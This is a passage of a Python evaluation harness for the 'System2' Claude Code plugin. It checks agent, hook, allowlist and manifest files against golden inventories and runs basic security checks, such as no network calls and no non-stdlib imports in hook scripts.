#!/usr/bin/env python3
"""System2 evaluation harness."""

import ast
import difflib
import io
import json
import os
import re
import runpy
import shutil
import subprocess
import sys
import tempfile
import time
from contextlib import redirect_stderr, redirect_stdout
from pathlib import Path
from typing import List, Optional, Tuple
from unittest.mock import patch

# Make plugin/scripts importable so we can reuse hook_security checks.
_PLUGIN_SCRIPTS = str(Path(__file__).resolve().parent.parent / "plugin" / "scripts")
if _PLUGIN_SCRIPTS not in sys.path:
    sys.path.insert(0, _PLUGIN_SCRIPTS)

from hook_security import check_no_external_deps, check_no_network_calls

# Configuration

# Resolve repo root relative to this script's location
SCRIPT_DIR = Path(__file__).resolve().parent
REPO_ROOT = SCRIPT_DIR.parent
GOLDENS_DIR = SCRIPT_DIR / "goldens"
FIXTURES_DIR = SCRIPT_DIR / "fixtures"
PLUGIN_DIR = "plugin"


# Helpers

def load_golden(name: str) -> dict:
    """Load a golden JSON file from evals/goldens/."""
    path = GOLDENS_DIR / name
    with open(path) as f:
        return json.load(f)


def read_file(rel_path: str) -> str:
    """Read a file relative to repo root. Returns content or empty string if missing."""
    full = REPO_ROOT / rel_path
    if full.is_file():
        return full.read_text(encoding="utf-8", errors="replace")
    return ""


def list_files(rel_dir: str, suffix: str = "") -> List[str]:
    """List filenames in a directory relative to repo root, optionally filtered by suffix."""
    full = REPO_ROOT / rel_dir
    if not full.is_dir():
        return []
    files = [f.name for f in full.iterdir() if f.is_file()]
    if suffix:
        files = [f for f in files if f.endswith(suffix)]
    return sorted(files)


def dir_exists(rel_path: str) -> bool:
    return (REPO_ROOT / rel_path).is_dir()


def file_exists(rel_path: str) -> bool:
    return (REPO_ROOT / rel_path).is_file()


def grep_dir(rel_dir: str, pattern: str, file_suffix: str = "") -> List[Tuple[str, int, str]]:
    """Search files in a directory for a regex pattern. Returns list of (filename, lineno, line)."""
    results = []
    compiled = re.compile(pattern)
    full = REPO_ROOT / rel_dir
    if not full.is_dir():
        return results
    for fpath in sorted(full.rglob("*")):
        if not fpath.is_file():
            continue
        if any(
            part in {".git", ".venv", ".pytest_cache", "node_modules", "__pycache__"}
            or part.endswith(".egg-info")
            for part in fpath.parts
        ):
            continue
        if file_suffix and not fpath.name.endswith(file_suffix):
            continue
        try:
            lines = fpath.read_text(encoding="utf-8", errors="replace").splitlines()
        except Exception:
            continue
        for i, line in enumerate(lines, 1):
            if compiled.search(line):
                results.append((str(fpath.relative_to(REPO_ROOT)), i, line.strip()))
    return results


def grep_file(rel_path: str, pattern: str) -> List[Tuple[int, str]]:
    """Search a single file for a regex pattern. Returns list of (lineno, line)."""
    results = []
    content = read_file(rel_path)
    if not content:
        return results
    compiled = re.compile(pattern)
    for i, line in enumerate(content.splitlines(), 1):
        if compiled.search(line):
            results.append((i, line.strip()))
    return results


def extract_frontmatter(content: str) -> Optional[str]:
    """Extract YAML frontmatter from a Markdown file (content between first two --- lines)."""
    lines = content.splitlines()
    if not lines or lines[0].strip() != "---":
        return None
    end = -1
    for i in range(1, len(lines)):
        if lines[i].strip() == "---":
            end = i
            break
    if end < 0:
        return None
    return "\n".join(lines[1:end])


# The former frontmatter check only regexed for a 'name:' field
def yaml_unsafe_reason(value: str) -> Optional[str]:
    if not isinstance(value, str) or not value:
        return None
    if value[0] in ('"', "'") and value[-1:] == value[0]:
        return None
    if ": " in value:
        return f"contains an unquoted ': ' -- invalid as a plain YAML scalar: {value!r}"
    if value.rstrip().endswith(":"):
        return f"ends with an unquoted ':' -- invalid as a plain YAML scalar: {value!r}"
    return None


def frontmatter_fields(fm: str) -> dict:
    """Naive single-line key: value parser, matching the shape emitted by
    _skill_frontmatter() in every backend (name/description on their own lines)."""
    fields = {}
    for line in fm.splitlines():
        if ":" not in line:
            continue
        key, _, value = line.partition(":")
        fields[key.strip()] = value.strip()
    return fields


# Result tracking

class EvalResult:
    def __init__(self, check_name: str, description: str, passed: bool, message: str = ""):
        self.check_name = check_name
        self.description = description
        self.passed = passed
        self.message = message

    def __str__(self):
        status = "PASS" if self.passed else "FAIL"
        msg = f"  [{status}] {self.check_name}: {self.description}"
        if not self.passed and self.message:
            msg += f"\n         {self.message}"
        return msg


results: List[EvalResult] = []


def record(check_name: str, description: str, passed: bool, message: str = ""):
    results.append(EvalResult(check_name, description, passed, message))


# Eval implementations

def check_claude_project_dir_occurrences_in_agents():
    """Zero CLAUDE_PROJECT_DIR occurrences in agents/"""
    hits = grep_dir(f"{PLUGIN_DIR}/agents", r"CLAUDE_PROJECT_DIR")
    record(
        'Path Migration: Zero CLAUDE_PROJECT_DIR occurrences in agents/',
        "Zero CLAUDE_PROJECT_DIR occurrences in agents/",
        len(hits) == 0,
        f"Found {len(hits)} occurrence(s): {hits[:3]}" if hits else "",
    )


def check_claude_hooks_or_claude_allowlists_paths_in_agents():
    """Zero .claude/hooks or .claude/allowlists paths in agents/"""
    hits = grep_dir(f"{PLUGIN_DIR}/agents", r"\.claude/(hooks|allowlists)")
    record(
        'Path Migration: Zero .claude/hooks or .claude/allowlists paths in agents/',
        "Zero .claude/(hooks|allowlists) paths in agents/",
        len(hits) == 0,
        f"Found {len(hits)} occurrence(s): {hits[:3]}" if hits else "",
    )


def check_hook_commands_use_claude_plugin_root_hooks():
    """All hook commands use CLAUDE_PLUGIN_ROOT/hooks/"""
    golden = load_golden("agent_inventory.json")
    missing = []
    for filename in golden["agents"]:
        content = read_file(f"{PLUGIN_DIR}/agents/{filename}")
        fm = extract_frontmatter(content)
        if fm is None:
            missing.append(f"{filename}: no frontmatter")
            continue
        # Every agent has at least one hook referencing hooks/
        if "CLAUDE_PLUGIN_ROOT" not in fm:
            # code-reviewer still references hooks via CLAUDE_PLUGIN_ROOT
            missing.append(f"{filename}: no CLAUDE_PLUGIN_ROOT in frontmatter")
        elif 'CLAUDE_PLUGIN_ROOT}/hooks/' not in fm:
            missing.append(f"{filename}: CLAUDE_PLUGIN_ROOT present but no /hooks/ path")
    record(
        'Path Migration: All hook commands use CLAUDE_PLUGIN_ROOT/hooks/',
        "All agent hook commands use CLAUDE_PLUGIN_ROOT/hooks/",
        len(missing) == 0,
        "; ".join(missing) if missing else "",
    )


def check_allowlist_args_use_claude_plugin_root_allowlists():
    """All allowlist args use CLAUDE_PLUGIN_ROOT/allowlists/"""
    golden = load_golden("agent_allowlist_bindings.json")
    missing = []
    for agent_name, allowlist_file in golden["bindings"].items():
        filename = f"{agent_name}.md"
        content = read_file(f"{PLUGIN_DIR}/agents/{filename}")
        fm = extract_frontmatter(content)
        if fm is None:
            missing.append(f"{filename}: no frontmatter")
            continue
        expected_fragment = f"CLAUDE_PLUGIN_ROOT}}/allowlists/{allowlist_file}"
        if expected_fragment not in fm:
            missing.append(f"{filename}: expected allowlist ref to {allowlist_file}")
    # Agents without allowlist should NOT have allowlist references
    for agent_name in golden["agents_without_allowlist"]:
        filename = f"{agent_name}.md"
        content = read_file(f"{PLUGIN_DIR}/agents/{filename}")
        fm = extract_frontmatter(content) or ""
        if "allowlists/" in fm:
            missing.append(f"{filename}: should not reference allowlists/ but does")
    record(
        'Path Migration: All allowlist args use CLAUDE_PLUGIN_ROOT/allowlists/',
        "All allowlist args use CLAUDE_PLUGIN_ROOT/allowlists/ with correct file",
        len(missing) == 0,
        "; ".join(missing) if missing else "",
    )


def check_hook_command_quoting_follows_expected_pattern():
    """Hook command quoting follows expected pattern"""
    # Pattern: '...  "${CLAUDE_PLUGIN_ROOT}/hooks/...'  (double quote around variable+path)
    golden = load_golden("agent_inventory.json")
    bad_quoting = []
    expected_pattern = re.compile(r'"\$\{CLAUDE_PLUGIN_ROOT\}/(?:hooks|allowlists)/[^"]*"')
    for filename in golden["agents"]:
        content = read_file(f"{PLUGIN_DIR}/agents/{filename}")
        fm = extract_frontmatter(content)
        if fm is None:
            continue
        for line in fm.splitlines():
            if "CLAUDE_PLUGIN_ROOT" in line and "command:" in line:
                # Check that the variable is properly wrapped in braces and double-quoted
                if "${CLAUDE_PLUGIN_ROOT}" not in line:
                    bad_quoting.append(f"{filename}: missing braces in CLAUDE_PLUGIN_ROOT")
                elif not expected_pattern.search(line):
                    bad_quoting.append(f"{filename}: unexpected quoting: {line.strip()}")
    record(
        'Path Migration: Hook command quoting follows expected pattern',
        'Hook command quoting uses "${CLAUDE_PLUGIN_ROOT}/..." pattern',
        len(bad_quoting) == 0,
        "; ".join(bad_quoting[:5]) if bad_quoting else "",
    )


def check_exactly_13_named_agent_md_files_in_agents():
    """Exactly 13 pipeline specialist .md files (plus declared utility agents) in agents/"""
    golden = load_golden("agent_inventory.json")
    expected_pipeline = set(golden["agents"].keys())
    expected_utility = set(golden.get("utility_agents", {}).keys())
    expected = expected_pipeline | expected_utility
    actual = set(list_files(f"{PLUGIN_DIR}/agents", ".md"))
    missing = expected - actual
    extra = actual - expected
    record(
        'File Inventory: Exactly 13 named agent .md files in agents/',
        f"Exactly {golden['expected_count']} pipeline agent .md files (plus {len(expected_utility)} utility agent) in agents/",
        missing == set() and extra == set() and len(expected_pipeline) == golden["expected_count"],
        f"missing={sorted(missing)}, extra={sorted(extra)}, count={len(actual)}"
        if missing or extra or len(expected_pipeline) != golden["expected_count"]
        else "",
    )


def check_md_files_in_claude_agents():
    """Zero .md files in .claude/agents/"""
    stale = list_files(".claude/agents", ".md")
    record(
        'File Inventory: Zero .md files in .claude/agents/',
        "Zero .md files in .claude/agents/",
        len(stale) == 0,
        f"Found {len(stale)} stale file(s): {stale}" if stale else "",
    )


def check_hook_file_counts_in_hooks():
    """Correct hook file counts in hooks/"""
    golden = load_golden("hook_inventory.json")
    actual_py = set(list_files(f"{PLUGIN_DIR}/hooks", ".py"))
    actual_regex = set(list_files(f"{PLUGIN_DIR}/hooks", ".regex"))
    expected_py = set(golden["python_files"])
    expected_regex = set(golden["regex_files"])
    missing_py = expected_py - actual_py
    extra_py = actual_py - expected_py
    missing_regex = expected_regex - actual_regex
    extra_regex = actual_regex - expected_regex
    ok = (
        len(actual_py) == golden["expected_py_count"]
        and len(actual_regex) == golden["expected_regex_count"]
        and not missing_py
        and not extra_py
        and not missing_regex
        and not extra_regex
    )
    msg_parts = []
    if missing_py:
        msg_parts.append(f"missing py: {sorted(missing_py)}")
    if extra_py:
        msg_parts.append(f"extra py: {sorted(extra_py)}")
    if missing_regex:
        msg_parts.append(f"missing regex: {sorted(missing_regex)}")
    if extra_regex:
        msg_parts.append(f"extra regex: {sorted(extra_regex)}")
    record(
        'File Inventory: Correct hook file counts in hooks/',
        f"{golden['expected_py_count']} .py and {golden['expected_regex_count']} .regex files in hooks/",
        ok,
        "; ".join(msg_parts) if msg_parts else "",
    )


def check_allowlist_file_count_in_allowlists():
    """Correct allowlist file count in allowlists/"""
    golden = load_golden("allowlist_inventory.json")
    # The active lease is orchestration state, not a stock allowlist.
    actual = set(list_files(f"{PLUGIN_DIR}/allowlists", ".regex")) - {".task-lease.regex"}
    expected = set(golden["files"])
    missing = expected - actual
    extra = actual - expected
    record(
        'File Inventory: Correct allowlist file count in allowlists/',
        f"Exactly {golden['expected_count']} .regex files in allowlists/",
        len(actual) == golden["expected_count"] and not missing,
        f"missing={sorted(missing)}, extra={sorted(extra)}, count={len(actual)}"
        if missing or extra or len(actual) != golden["expected_count"]
        else "",
    )


def check_monitor_hooks():
    """Only the fixed first-party monitor may register plugin-wide handlers."""
    hooks = json.loads(read_file("plugin/hooks/hooks.json"))["hooks"]
    expected = {"UserPromptSubmit", "SubagentStart", "SubagentStop", "PreToolUse", "PostToolUse",
                "PostToolUseFailure", "PostToolBatch", "PermissionRequest", "Elicitation",
                "Stop", "StopFailure", "Interrupt", "SessionEnd"}
    folder = "scripts/_system2_compiler/system2_compiler/monitoring"
    command = (f'case "$OS" in Windows_NT) exec node "${{CLAUDE_PLUGIN_ROOT}}/{folder}/launcher.cjs" claude;; '
               f'*) exec python3 -ISB "${{CLAUDE_PLUGIN_ROOT}}/{folder}/hook.py" claude;; esac')
    handler = [{"hooks": [{"type": "command", "command": command, "timeout": 5,
                           "shell": "bash", "onFailure": "continue"}]}]
    record("First-party monitor hook inventory", "Only fixed advisory handlers shipped",
           hooks == dict.fromkeys(expected, handler) and all(
               file_exists(f"{PLUGIN_DIR}/{folder}/{file}") for file in ("hook.py", "launcher.cjs")),
           "Missing or unexpected global hook")


def check_plugin_json_valid_json_with_correct_fields():
    """plugin.json valid JSON with correct fields"""
    golden = load_golden("manifest_schemas.json")
    path = golden["plugin_json"]["path"]
    errors = []
    content = read_file(path)
    if not content:
        errors.append(f"{path} does not exist or is empty")
    else:
        try:
            data = json.loads(content)
        except json.JSONDecodeError as e:
            errors.append(f"{path} is not valid JSON: {e}")
            data = None
        if data is not None:
            for field in golden["plugin_json"]["required_field_names"]:
                if field not in data:
                    errors.append(f"missing field: {field}")
            expected_fields = {
                **golden["plugin_json"]["required_fields"],
                "version": read_file(golden["version_file"]["path"]).strip(),
            }
            for field, expected in expected_fields.items():
                # Support dotted keys for nested access (e.g. "author.name")
                parts = field.split(".")
                actual = data
                for part in parts:
                    actual = actual.get(part) if isinstance(actual, dict) else None
                if actual != expected:
                    errors.append(f"{field}: expected {expected!r}, got {actual!r}")
    record(
        'Manifests: plugin.json valid JSON with correct fields',
        "plugin.json valid JSON with correct fields",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_marketplace_json_valid_json_with_correct_fields():
    """marketplace.json valid JSON with correct fields"""
    golden = load_golden("manifest_schemas.json")
    path = golden["marketplace_json"]["path"]
    errors = []
    content = read_file(path)
    if not content:
        errors.append(f"{path} does not exist or is empty")
    else:
        try:
            data = json.loads(content)
        except json.JSONDecodeError as e:
            errors.append(f"{path} is not valid JSON: {e}")
            data = None
        if data is not None:
            for field in golden["marketplace_json"]["required_field_names"]:
                if field not in data:
                    errors.append(f"missing field: {field}")
            for field, expected in golden["marketplace_json"]["required_fields"].items():
                actual = data.get(field)
                if actual != expected:
                    errors.append(f"{field}: expected {expected!r}, got {actual!r}")
            plugins = data.get("plugins", [])
            expected_length = golden["marketplace_json"]["plugins_length"]
            if len(plugins) != expected_length:
                errors.append(f"plugins length: expected {expected_length!r}, got {len(plugins)!r}")
            elif not plugins:
                errors.append("plugins array is empty")
            else:
                first_entry = plugins[0]
                expected_fields = {
                    **golden["marketplace_json"]["plugins_first_entry"],
                    "version": read_file(golden["version_file"]["path"]).strip(),
                }
                for field, expected in expected_fields.items():
                    actual = first_entry.get(field)
                    if actual != expected:
                        errors.append(
                            f"plugins[0].{field}: expected {expected!r}, got {actual!r}"
                        )
    record(
        'Manifests: marketplace.json valid JSON with correct fields',
        "marketplace.json valid JSON with correct fields",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_version_file_matches_plugin_json_version():
    """VERSION file matches plugin.json version"""
    golden = load_golden("manifest_schemas.json")
    version_path = golden["version_file"]["path"]
    version_content = read_file(version_path).strip()
    plugin_content = read_file(golden["plugin_json"]["path"])
    errors = []
    if not version_content:
        errors.append(f"{version_path} does not exist or is empty")
    try:
        plugin_data = json.loads(plugin_content) if plugin_content else {}
        plugin_version = plugin_data.get("version", "")
    except json.JSONDecodeError:
        plugin_version = ""
        errors.append("plugin.json is not valid JSON")
    if version_content != plugin_version:
        errors.append(f"VERSION ({version_content!r}) != plugin.json version ({plugin_version!r})")
    record(
        'Manifests: VERSION file matches plugin.json version',
        "VERSION file matches plugin.json version",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_skill_directory_inventory_exact_set_per_skill_skill_md_sanity():
    """skill directory inventory exact-set + per-skill SKILL.md sanity"""
    golden = load_golden("skill_inventory.json")
    skills_dir = REPO_ROOT / golden["skills_dir"]
    errors = []
    if not skills_dir.is_dir():
        errors.append(f"{golden['skills_dir']} does not exist or is not a directory")
        actual_skills = set()
    else:
        actual_skills = {p.name for p in skills_dir.iterdir() if p.is_dir()}
    required_skills = set(golden["required_skills"])
    missing = sorted(required_skills - actual_skills)
    extra = sorted(actual_skills - required_skills)
    if missing:
        errors.append(f"missing skill directories: {missing}")
    if extra:
        errors.append(f"unexpected skill directories: {extra}")
    if golden.get("require_skill_md"):
        for skill in sorted(required_skills & actual_skills):
            content = read_file(f"{golden['skills_dir']}/{skill}/SKILL.md")
            if not content:
                errors.append(f"{skill}/SKILL.md does not exist or is empty")
                continue
            fm = extract_frontmatter(content)
            if fm is None:
                errors.append(f"{skill}/SKILL.md: no frontmatter")
                continue
            name_match = re.search(r"^name:\s*(.+)$", fm, re.MULTILINE)
            if not name_match:
                errors.append(f"{skill}/SKILL.md: no 'name:' field in frontmatter")
            else:
                actual_name = name_match.group(1).strip()
                if actual_name != skill:
                    errors.append(f"{skill}/SKILL.md: name={actual_name!r}, expected={skill!r}")
            for key, value in frontmatter_fields(fm).items():
                reason = yaml_unsafe_reason(value)
                if reason:
                    errors.append(f"{skill}/SKILL.md: frontmatter {key!r} {reason}")
    record(
        'Manifests: skill directory inventory exact-set + per-skill SKILL.md sanity',
        "Skill directory inventory exact-set + per-skill SKILL.md sanity",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_skills_init_skill_md_template_content_matches_claude_md():
    """Canonical workflow lives in skills/run/SKILL.md; init is retired and root CLAUDE.md has no duplicate persona"""
    run_content = read_file(f"{PLUGIN_DIR}/skills/run/SKILL.md")
    init_content = read_file(f"{PLUGIN_DIR}/skills/init/SKILL.md")
    claude_content = read_file("CLAUDE.md").strip()
    errors = []
    if not run_content:
        errors.append("skills/run/SKILL.md does not exist or is empty")
    else:
        fm = extract_frontmatter(run_content) or ""
        if "disable-model-invocation: true" not in fm:
            errors.append("skills/run/SKILL.md missing 'disable-model-invocation: true' in frontmatter")
        begin_marker = "<!-- BEGIN SYSTEM2 WORKFLOW -->"
        end_marker = "<!-- END SYSTEM2 WORKFLOW -->"
        begin_idx = run_content.find(begin_marker)
        end_idx = run_content.find(end_marker)
        if begin_idx < 0:
            errors.append(f"skills/run/SKILL.md missing '{begin_marker}' marker")
        elif end_idx < 0 or end_idx <= begin_idx:
            errors.append(f"skills/run/SKILL.md missing '{end_marker}' marker")
        elif not run_content[begin_idx + len(begin_marker):end_idx].strip():
            errors.append("skills/run/SKILL.md workflow block is empty")
    if not init_content:
        errors.append("skills/init/SKILL.md does not exist or is empty")
    else:
        if "---BEGIN TEMPLATE---" in init_content or "# Claude System2 Persona" in init_content:
            errors.append("skills/init/SKILL.md must not retain a duplicate workflow template")
        if "--force" in init_content:
            errors.append("skills/init/SKILL.md must not retain --force overwrite behavior")
    if not claude_content:
        errors.append("CLAUDE.md does not exist or is empty")
    elif "# Claude System2 Persona" in claude_content:
        errors.append("Root CLAUDE.md must not retain a second maintained copy of the orchestration persona")
    record(
        'Template Consistency: canonical workflow in skills/run/SKILL.md without duplicate persona',
        "skills/run/SKILL.md is the single canonical workflow source",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_no_claude_agents_path_in_claude_md_or_template():
    """No .claude/agents/ path in CLAUDE.md or canonical run workflow"""
    errors = []
    for path in ["CLAUDE.md", f"{PLUGIN_DIR}/skills/run/SKILL.md"]:
        hits = grep_file(path, r"\.claude/agents/")
        if hits:
            errors.append(f"{path}: {len(hits)} occurrence(s) at line(s) {[h[0] for h in hits]}")
    record(
        'Template Consistency: No .claude/agents/ path in CLAUDE.md or template',
        "No .claude/agents/ path in CLAUDE.md or canonical run workflow",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_template_contains_all_required_section_headings():
    """Canonical workflow contains all required section headings"""
    golden = load_golden("template_sections.json")
    content = read_file(f"{PLUGIN_DIR}/skills/run/SKILL.md")
    missing = []
    for heading in golden["required_headings"]:
        if heading not in content:
            missing.append(heading)
    record(
        'Template Consistency: Template contains all required section headings',
        "Canonical workflow contains all required section headings",
        len(missing) == 0,
        f"Missing headings: {missing}" if missing else "",
    )


def check_delegation_map_names_match_agent_filenames():
    """Delegation map names match pipeline agent filenames (excluding utility agents)"""
    golden = load_golden("delegation_map.json")
    inv = load_golden("agent_inventory.json")
    utility_files = set(inv.get("utility_agents", {}).keys())
    agent_files = [f for f in list_files(f"{PLUGIN_DIR}/agents", ".md") if f not in utility_files]
    agent_names_from_files = sorted(f.replace(".md", "") for f in agent_files)
    delegation_names = sorted(golden["delegation_order"])
    missing_in_files = set(delegation_names) - set(agent_names_from_files)
    missing_in_map = set(agent_names_from_files) - set(delegation_names)
    errors = []
    if missing_in_files:
        errors.append(f"In delegation map but no file: {sorted(missing_in_files)}")
    if missing_in_map:
        errors.append(f"File exists but not in delegation map: {sorted(missing_in_map)}")
    record(
        'Orchestrator Consistency: Delegation map names match agent filenames',
        "Delegation map names match agent filenames",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_agent_frontmatter_name_field_matches_filename():
    """Agent frontmatter name: field matches filename"""
    golden = load_golden("agent_inventory.json")
    all_agents = {**golden["agents"], **golden.get("utility_agents", {})}
    errors = []
    for filename, expected_name in all_agents.items():
        content = read_file(f"{PLUGIN_DIR}/agents/{filename}")
        fm = extract_frontmatter(content)
        if fm is None:
            errors.append(f"{filename}: no frontmatter found")
            continue
        # Find name: field
        name_match = re.search(r"^name:\s*(.+)$", fm, re.MULTILINE)
        if not name_match:
            errors.append(f"{filename}: no 'name:' field in frontmatter")
        else:
            actual_name = name_match.group(1).strip()
            if actual_name != expected_name:
                errors.append(f"{filename}: name={actual_name!r}, expected={expected_name!r}")
    record(
        'Orchestrator Consistency: Agent frontmatter name: field matches filename',
        "Agent frontmatter name: matches filename",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_agent_allowlist_bindings_match_design_spec():
    """Agent allowlist bindings match design spec"""
    golden = load_golden("agent_allowlist_bindings.json")
    errors = []
    for agent_name, expected_allowlist in golden["bindings"].items():
        filename = f"{agent_name}.md"
        content = read_file(f"{PLUGIN_DIR}/agents/{filename}")
        fm = extract_frontmatter(content)
        if fm is None:
            errors.append(f"{filename}: no frontmatter")
            continue
        # Look for the allowlist reference
        pattern = r"allowlists/(\S+\.regex)"
        matches = re.findall(pattern, fm)
        # Remove trailing quote marks from matches
        matches = [m.rstrip('"\'') for m in matches]
        if expected_allowlist not in matches:
            errors.append(
                f"{agent_name}: expected allowlist {expected_allowlist!r}, found {matches}"
            )
    record(
        'Orchestrator Consistency: Agent allowlist bindings match design spec',
        "Agent allowlist bindings match design spec",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_deleted_infrastructure_files_do_not_exist():
    """Deleted infrastructure files do not exist"""
    must_not_exist = [
        ("manifest.json", "file"),
        (".system2", "dir"),
        (".claude/commands/update-system2.md", "file"),
        ("tests", "dir"),
    ]
    still_exist = []
    for path, kind in must_not_exist:
        if kind == "file" and file_exists(path):
            still_exist.append(path)
        elif kind == "dir" and dir_exists(path):
            still_exist.append(path + "/")
    record(
        'Cleanup: Deleted infrastructure files do not exist',
        "Deleted infrastructure files/dirs do not exist",
        len(still_exist) == 0,
        f"Still exist: {still_exist}" if still_exist else "",
    )


def check_no_system2_entries_in_gitignore():
    """No .system2/ entries in .gitignore"""
    hits = grep_file(".gitignore", r"\.system2/")
    record(
        'Cleanup: No .system2/ entries in .gitignore',
        "No .system2/ entries in .gitignore",
        len(hits) == 0,
        f"Found {len(hits)} .system2/ entries" if hits else "",
    )


def check_spec_pattern_in_gitignore():
    """spec*/ pattern in .gitignore"""
    hits = grep_file(".gitignore", r"spec\*/")
    record(
        'Cleanup: spec*/ pattern in .gitignore',
        "spec*/ pattern preserved in .gitignore",
        len(hits) > 0,
        "spec*/ pattern not found in .gitignore" if not hits else "",
    )


def _matches(pattern: str, is_regex: bool, text: str) -> bool:
    return bool(re.search(pattern, text)) if is_regex else pattern in text


def _resolve_doc_set(golden: dict) -> Tuple[List[str], List[str]]:
    """Resolve the golden's doc_set to (rel_paths, errors)."""
    spec = golden.get("doc_set", {"always": ["README.md"], "globs": []})
    errors: List[str] = []
    paths: List[str] = []
    for rel in spec.get("always", []):
        if not (REPO_ROOT / rel).is_file():
            errors.append(f"doc_set: required file {rel!r} does not exist")
        else:
            paths.append(rel)
    for pattern in spec.get("globs", []):
        hits = sorted(
            str(p.relative_to(REPO_ROOT))
            for p in REPO_ROOT.glob(pattern)
            if p.is_file()
        )
        if not hits:
            errors.append(f"doc_set: glob {pattern!r} matched no files")
        paths.extend(h for h in hits if h not in paths)
    return paths, errors


def check_documentation_set_has_required_patterns_no_prohibited_patterns():
    """documentation set has required patterns, no prohibited patterns"""
    golden = load_golden("required_readme_patterns.json")
    doc_set, errors = _resolve_doc_set(golden)
    contents = {rel: read_file(rel) for rel in doc_set}

    if not errors:
        for rule in golden["must_contain"]:
            pattern = rule["pattern"]
            is_regex = rule.get("is_regex", False)
            scope = rule.get("scope", "readme")
            # 'readme' pins the pattern to README.md itself; 'doc_set' accepts it
            # anywhere in the set, so per-harness detail may live under docs/.
            targets = ["README.md"] if scope == "readme" else doc_set
            if not any(_matches(pattern, is_regex, contents.get(t, "")) for t in targets):
                where = "README.md" if scope == "readme" else "the documentation set"
                errors.append(f"must_contain: {rule['id']} -- {pattern!r} not found in {where}")
        # Prohibitions apply to every page in the set: moving prose out of README
        # must never be a way to reintroduce a banned pattern.
        for rule in golden["must_not_contain"]:
            pattern = rule["pattern"]
            is_regex = rule.get("is_regex", False)
            for rel in doc_set:
                if _matches(pattern, is_regex, contents[rel]):
                    errors.append(f"must_not_contain: {rule['id']} -- {pattern!r} found in {rel}")
    record(
        'Documentation: documentation set has required patterns, no prohibited patterns',
        "Documentation set has required patterns, no prohibited patterns",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def _prohibited_pattern_hits(rule: dict):
    """Search a rule's file or directory scope and apply its exclusions."""
    scope = rule["scope"]
    exclude_files = set(rule.get("exclude_files", []))
    exclude_dirs = tuple(rule.get("exclude_dirs", []) or [])
    if (REPO_ROOT / scope).is_dir():
        hits = grep_dir(scope, rule["pattern"])
        return [
            hit for hit in hits
            if hit[0] not in exclude_files
            and not hit[0].startswith(exclude_dirs)
        ]
    if scope in exclude_files:
        return []
    return grep_file(scope, rule["pattern"])


def check_no_requirement_ids_in_implementation_files():
    """Implementation files contain no REQ- IDs."""
    golden = load_golden("prohibited_patterns.json")
    errors = []
    for rule in golden["rules"]:
        if not rule["id"].startswith("no-req-ids"):
            continue
        hits = _prohibited_pattern_hits(rule)
        if hits and len(hits[0]) == 3:
            locations = [f"{hit[0]}:{hit[1]}" for hit in hits[:3]]
        else:
            locations = [f"line {hit[0]}" for hit in hits[:3]]
        if hits:
            errors.append(
                f"{rule['id']} in {rule['scope']}: "
                f"{len(hits)} hit(s) at {locations}"
            )
    record(
        "Documentation: implementation files contain no REQ- IDs",
        "Implementation files contain no REQ- IDs",
        not errors,
        "; ".join(errors),
    )


def check_no_non_stdlib_imports_in_hook_scripts():
    """No non-stdlib imports in hook scripts"""
    errors = []
    hook_dir = REPO_ROOT / PLUGIN_DIR / "hooks"
    if hook_dir.is_dir():
        for fpath in sorted(hook_dir.glob("*.py")):
            errors.extend(check_no_external_deps(str(fpath)))
    record(
        'Security: No non-stdlib imports in hook scripts',
        "No non-stdlib imports in hook scripts",
        len(errors) == 0,
        "; ".join(errors[:5]) if errors else "",
    )


def check_no_network_calls_in_hook_scripts():
    """No network calls in hook scripts"""
    errors = []
    hook_dir = REPO_ROOT / PLUGIN_DIR / "hooks"
    if hook_dir.is_dir():
        for fpath in sorted(hook_dir.glob("*.py")):
            errors.extend(check_no_network_calls(str(fpath)))
    record(
        'Security: No network calls in hook scripts',
        "No network calls in hook scripts",
        len(errors) == 0,
        f"Found network call patterns: {errors[:3]}" if errors else "",
    )


def check_safety_instruction_present_in_claude_md_and_template():
    """Safety instruction present in canonical run workflow"""
    errors = []
    for path in [f"{PLUGIN_DIR}/skills/run/SKILL.md"]:
        content = read_file(path)
        if "untrusted input" not in content:
            errors.append(f"{path}: 'untrusted input' safety instruction not found")
    record(
        'Security: Safety instruction present in canonical run workflow',
        "Safety instruction present in canonical run workflow",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def check_allowlist_regex_files_contain_valid_regex():
    """All allowlist .regex files contain valid regex"""
    errors = []
    allowlist_dir = REPO_ROOT / PLUGIN_DIR / "allowlists"
    if allowlist_dir.is_dir():
        for fpath in sorted(allowlist_dir.glob("*.regex")):
            if fpath.name == ".task-lease.regex":
                continue
            content = fpath.read_text(encoding="utf-8", errors="replace").strip()
            if not content:
                errors.append(f"{fpath.name}: empty file")
                continue
            # Stock policies are single expressions; legacy policies can have alternatives.
            lines = [
                line.strip()
                for line in content.splitlines()
                if line.strip() and not line.strip().startswith("#")
            ]
            if not lines:
                errors.append(f"{fpath.name}: no active patterns")
                continue
            combined = "|".join(lines)
            try:
                re.compile(combined)
            except re.error as e:
                errors.append(f"{fpath.name}: invalid regex: {e}")
    else:
        errors.append(f"{PLUGIN_DIR}/allowlists/ directory not found")
    record(
        'Security: All allowlist .regex files contain valid regex',
        "All allowlist .regex files contain valid regex",
        len(errors) == 0,
        "; ".join(errors) if errors else "",
    )


def _check_fixture_paths(workspace, policy, cases, *, home=None):
    checker = REPO_ROOT / PLUGIN_DIR / "hooks" / "validate-file-paths.py"
    errors = []
    for label, paths, code, *diagnostics in cases:
        result = subprocess.run(
            [sys.executable, "-B", str(checker), str(policy)],
            cwd=workspace,
            env={**os.environ, "HOME": str(home if home is not None else workspace),
                 "TOOL_INPUT": json.dumps(paths)},
            capture_output=True,
            text=True,
            timeout=10,
        )
        if (result.returncode != code or result.stdout or
                (not diagnostics and result.stderr) or
                any(text not in result.stderr for text in diagnostics)):
            errors.append(label)
    return errors


def check_standalone_stock_role_paths():
    """Standalone stock roles classify disposable write paths consistently."""
    errors = []
    total = 0
